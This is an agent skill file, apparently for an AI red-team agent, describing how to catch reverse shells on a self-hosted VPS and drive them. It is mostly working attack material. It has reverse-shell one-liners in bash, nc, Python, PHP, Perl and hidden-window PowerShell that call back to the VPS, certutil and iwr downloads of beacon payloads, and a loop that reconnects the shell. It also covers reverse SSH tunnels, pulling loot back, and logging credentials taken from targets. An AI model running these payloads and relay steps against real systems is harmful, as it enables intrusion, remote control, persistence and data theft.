---
name: vps-reverse-shell
description: Use your own VPS (<YOUR_VPS_IP>, SSH key login) for reverse shell landings and relay: 9000-9999 listeners, driving non-interactive sessions, payload delivery, reverse tunnels
whenToUse: When the target cannot call back to this machine / you need a fixed public listening port / you need a long-lived hop / you need the agent itself to send commands to the reverse shell
role: exploit
enabled: true
---

# VPS relay and reverse shells (<YOUR_VPS_IP>)

A self-hosted public VPS serves as the **reverse shell landing point + payload distribution point + internal network relay hop**. The target only needs internet access;
it bounces a shell to a port in 9000-9999 on the VPS; the agent sends commands and reads output back **non-interactively** through tmux sessions.

## When to use / when not to

| Scenario | Choice |
| --- | --- |
| The target can connect directly to this machine (same segment, has a public IP) | Listen locally; **no need** for the VPS |
| The target can only egress and this machine is behind NAT | ✅ use the VPS; this is the main scenario |
| The target is a cloud host/container with restricted egress but can reach 80/443 | ✅ use the VPS's 9000-9999 (if restricted, use 443/80-style ports, see troubleshooting) |
| You only need to run one command and get the result | Prefer the HTTP channel of a web bug/RCE; it is steadier and stealthier than a reverse shell |

## Assets and credentials

```
Host    : <YOUR_VPS_IP> (Tencent Cloud, Ubuntu 24.04, 2C2G, hostname <VPS_HOSTNAME>)
User    : ubuntu (passwordless sudo)
Private key : ~/.dsh/redteam/toolkit/vps/id_rsa          ← permissions 600; do not copy it into repos/chat
Usable ports: 9000-9999                                   ← the cloud security group only allows this range
Tool script: ~/.dsh/redteam/toolkit/vps/vps.sh
```

**Key discipline**: the private key lives only at the path above. Never write private key material into skill files, reports, repositories or conversations.

Long-term occupied ports: **9001 / 9007 / 9009 (plus other temporary services such as 9008)**, along with tmux sessions `cap / sh / up / www`.
**These are not part of this drill; do not kill them or overwrite them.**

## Quick start

```bash
VPS=~/.dsh/redteam/toolkit/vps/vps.sh

$VPS status                 # see VPS status, free ports, existing sessions
$VPS listen                 # pick a free port automatically and listen ($VPS listen 9000 also works)
# → once you have a port, use the bug on the target to run the reverse command (see the next section)
$VPS send 9000 'id; uname -a'      # after the target calls back, send a command
$VPS read 9000 60                  # read the output back
$VPS kill 9000                     # clean up when done
```

`listen` uses tmux + rlwrap + an **automatic re-listen loop**: when a connection drops it starts listening again, which suits repeated triggering.

## Tool usage (vps.sh)

| Subcommand | Purpose |
| --- | --- |
| `status` | VPS identity, OS, tool readiness, 9000-9999 occupancy, tmux sessions |
| `port` | Return a free port in 9000-9999 |
| `listen [port]` | Start a persistent listener (auto-selects when omitted) and print the target-side command template |
| `sessions` | List tmux sessions on the VPS |
| `send <port> '<cmd>'` | **Send a command into the live reverse shell** (the agent's main use) |
| `read <port> [lines]` | Read back the session's recent output (200 lines by default) |
| `watch <port>` | Keep refreshing the output (for humans) |
| `attach <port>` | Take over the session from a local tmux (for humans; exit with `Ctrl-B D`) |
| `kill <port>` | Close the listener + clean up the session + free the port |
| `serve [port] [dir]` | Start an HTTP service on the VPS so the target can download payloads (9008 by default) |
| `push <local> [remote]` | Upload a file to the VPS |
| `get <remote> [local]` | Fetch a file back from the VPS (pull target artifacts back) |
| `sh '<command>'` | Run an arbitrary command straight on the VPS |

Environment variables can override: `VPS_HOST`, `VPS_KEY`.

## Target-side reverse payloads (use the port you passed to listen)

```bash
# Bash (most common)
bash -c 'bash -i >& /dev/tcp/<YOUR_VPS_IP>/9000 0>&1'
bash -c 'exec bash -i &>/dev/tcp/<YOUR_VPS_IP>/9000 <&1'

# nc family (versions with -e)
nc <YOUR_VPS_IP> 9000 -e /bin/bash
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc <YOUR_VPS_IP> 9000 > /tmp/f

# Python (fallback when there is no nc; works with python2/3)
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("<YOUR_VPS_IP>",9000));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call(["/bin/bash","-i"])'

# PHP (common after web-side getshell)
php -r '$s=fsockopen("<YOUR_VPS_IP>",9000);exec("/bin/bash -i <&3 >&3 2>&3");'

# Perl
perl -e 'use Socket;$i="<YOUR_VPS_IP>";$p=9000;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");'

# Windows PowerShell
powershell -nop -w hidden -c "$c=New-Object Net.Sockets.TCPClient('<YOUR_VPS_IP>',9000);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([Text.Encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length)}"
```

**URL encoding**: when going through a web bug (command injection/RCE), URL-encode the whole payload before passing it as a parameter, so `&` and `>` are not truncated.

## Session upgrading and stabilization

A bare `nc` shell has no TTY: no `sudo`, no `su`, and `vi` and `top` misbehave. Upgrade it:

```bash
# run on the target (python3 is the most likely to be installed)
python3 -c 'import pty;pty.spawn("/bin/bash")'
# or
script -qc /bin/bash /dev/null
```

```bash
# local side (after attach) so Ctrl-C/arrow keys behave
# in the reverse shell: Ctrl-Z first
stty raw -echo; fg
# press Enter twice, then
export TERM=xterm; export SHELL=/bin/bash; stty rows 40 cols 160
```

**A steadier option: a socat full-TTY listener** (socat is installed on the VPS):

```bash
$VPS sh "tmux new-session -d -s rt-pty -t '' 'socat file:\`tty\`,raw,echo=0 tcp-listen:9000,reuseaddr'"
# target side
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:<YOUR_VPS_IP>:9000
```

Auto-reconnect on drop (loop on the target):

```bash
while true; do bash -c 'bash -i >& /dev/tcp/<YOUR_VPS_IP>/9000 0>&1'; sleep 10; done &
```

## Payload delivery (the VPS as a file relay)

```bash
$VPS serve 9100 ~/rt/payloads        # start an HTTP service on the VPS
$VPS push ./suo5 /home/ubuntu/rt/payloads/
# target side (Linux)
curl -O http://<YOUR_VPS_IP>:9100/suo5  or  wget http://<YOUR_VPS_IP>:9100/suo5
# target side (Windows)
certutil -urlcache -split -f http://<YOUR_VPS_IP>:9100/beacon.exe C:\Windows\Temp\a.exe
powershell -c "iwr http://<YOUR_VPS_IP>:9100/beacon.exe -OutFile C:\Windows\Temp\a.exe"
```

**Retrieving loot**: `$VPS get /home/ubuntu/rt/loot/dump.zip ~/.dsh/redteam/engagements/<target>/runs/`

## Reverse tunnels and relay

When the target is internal and this machine cannot reach it, use the VPS as a hop:

```bash
# reverse tunnel: VPS:9200 → target internal 10.0.0.5:8080 (run on the target)
ssh -R 9200:10.0.0.5:8080 -N -f -o StrictHostKeyChecking=no -i <key on the target> ubuntu@<YOUR_VPS_IP>
# afterwards reach it from this machine through the VPS: ssh -L 8080:127.0.0.1:9200 ubuntu@<YOUR_VPS_IP>

# socat port forward (on the VPS)
$VPS sh "tmux new-session -d -s fwd-9200 'socat TCP-LISTEN:9200,reuseaddr,fork TCP:10.0.0.5:8080'"
```

For WebShell scenarios pair with the skill `suo5-tunnel`: put the suo5 client on this machine, push the server side to the target; a tunnel exit through the VPS is steadier.

## Discipline (must follow)

1. **Port discipline**: use only 9000-9999; run `$VPS port` or `$VPS status` to confirm a port is free before listening; **never occupy or kill 9001, 9007, 9009, or the `cap/sh/up/www` sessions**.
2. **Always run `$VPS kill <port>` when done**; do not leave bare listeners behind (they consume resources and leave traces).
3. **Credentials go into the local database, not the VPS**: passwords/hashes taken from the target go into the local asset DB with `redteam_credential_add` (plaintext `secret_value`), artifacts go into local `runs/`; **do not write credentials into the VPS home directory**.
4. **The VPS IP is visible to the target**: it is part of this drill's infrastructure; do not leave additional personal information on the target beyond it.
5. **Persistence**: for each shell obtained, record with `redteam_access_add` (host/account/method/privilege/session reference); each credential with `redteam_credential_add`; archive attack scripts with `redteam_attack_file_add`.
6. **Every command sent with `send` must be provable from the `read` output**; redirect important output to a file first and `get` it back, so the tmux scrollback does not get flushed.

## Troubleshooting

| Symptom | Handling |
| --- | --- |
| The target cannot call back | First confirm the listener really exists: `$VPS sessions` + `$VPS sh "ss -ltnp \| grep <port>"`; then confirm the target's egress (on the target, `curl -s http://<YOUR_VPS_IP>:<port>` connecting successfully means the port is reachable) |
| Port out of range / switching ports | The cloud security group only allows 9000-9999; anything outside the range fails for sure |
| Repeated disconnects | Add a `while true` reconnect loop on the target; or use the socat full-TTY setup |
| Output appears but commands do not run | The payload was truncated by the URL (`&`/`>`); URL-encode the whole thing |
| Garbled non-ASCII text | On the target `export LANG=C.UTF-8`, or set tmux to `tmux set -t rt-<port> utf8 on` before `read` |
| No TTY, `sudo` errors | Upgrade the PTY (see above) |
| Local probes report "everything connects" | The local gateway answers SYN-ACK on any port; **local `nc -z` cannot judge whether a VPS port is reachable** — verify from an external node or from the target itself |

## Relationship to other skills

- `suo5-tunnel`: WebShell → SOCKS5 tunnel; the exit can go through this VPS
- `webshell-toolkit`: Behinder/Godzilla/AntSword — managing a WebShell once you have one
- `cn-proxy-pool`: layer a proxy on when you need domestic egress IPs (do not change local network configuration)
- `active-scan` / `fofa-recon`: continue mapping once the internal network is reachable
